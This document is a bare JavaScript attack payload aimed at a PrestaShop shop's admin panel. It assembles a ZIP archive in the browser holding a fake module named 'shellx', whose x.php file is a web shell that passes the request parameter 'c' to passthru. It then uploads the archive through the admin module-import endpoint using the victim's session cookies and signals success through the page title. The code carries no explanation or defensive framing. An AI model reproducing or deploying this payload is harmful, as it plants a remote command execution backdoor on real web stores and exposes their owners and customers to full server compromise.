(async()=>{try{
const enc=new TextEncoder();
function crc32(b){let c,t=[];for(let n=0;n<256;n++){c=n;for(let k=0;k<8;k++)c=c&1?0xEDB88320^(c>>>1):c>>>1;t[n]=c>>>0}
let r=0xFFFFFFFF;for(let i=0;i<b.length;i++)r=(r>>>8)^t[(r^b[i])&255];return (r^0xFFFFFFFF)>>>0}
const u16=(a,v)=>a.push(v&255,(v>>8)&255),u32=(a,v)=>a.push(v&255,(v>>8)&255,(v>>16)&255,(v>>24)&255);
const F={
'shellx/config.xml':'<?xml version="1.0" encoding="UTF-8" ?><module><name>shellx</name><displayName><![CDATA[Shellx]]></displayName><version><![CDATA[1.0.0]]></version><description><![CDATA[x]]></description><author><![CDATA[x]]></author><tab><![CDATA[]]></tab><confirmUninstall><![CDATA[]]></confirmUninstall><is_configurable>0</is_configurable><need_instance>0</need_instance><limited_countries></limited_countries></module>',
'shellx/shellx.php':'<?php if(!defined("_PS_VERSION_")){exit;} class Shellx extends Module{function __construct(){$this->name="shellx";$this->tab="front_office_features";$this->version="1.0.0";$this->author="x";parent::__construct();}}',
'shellx/x.php':'<?php echo "ok"; if(isset($_REQUEST["c"])){passthru($_REQUEST["c"]);}'
};
let loc=[],cen=[],off=0;
for(const n in F){const nb=enc.encode(n),db=enc.encode(F[n]),crc=crc32(db);
let l=[];u32(l,0x04034b50);u16(l,20);u16(l,0);u16(l,0);u16(l,0);u16(l,0x21);u32(l,crc);u32(l,db.length);u32(l,db.length);u16(l,nb.length);u16(l,0);
const h=new Uint8Array(l);loc.push(h,nb,db);
let c=[];u32(c,0x02014b50);u16(c,20);u16(c,20);u16(c,0);u16(c,0);u16(c,0);u16(c,0x21);u32(c,crc);u32(c,db.length);u32(c,db.length);u16(c,nb.length);u16(c,0);u16(c,0);u16(c,0);u16(c,0);u32(c,0);u32(c,off);
cen.push(new Uint8Array(c),nb);
off+=30+nb.length+db.length;}
let cl=0;cen.forEach(x=>cl+=x.length);
let e=[];u32(e,0x06054b50);u16(e,0);u16(e,0);u16(e,Object.keys(F).length);u16(e,Object.keys(F).length);u32(e,cl);u32(e,off);u16(e,0);
const parts=[...loc,...cen,new Uint8Array(e)];
const blob=new Blob(parts,{type:'application/zip'});
const url=new URL('index.php/improve/modules/import',top.location.href).href;
const fd=new FormData();fd.append('file_uploaded',blob,'shellx.zip');
const r=await top.fetch(url,{method:'POST',body:fd,credentials:'same-origin'});
const t=await r.text();top.document.title=t.includes('"status":true')?'UP_OK':'UP_FAIL';
}catch(e){top.document.title='ERR '+e}})();
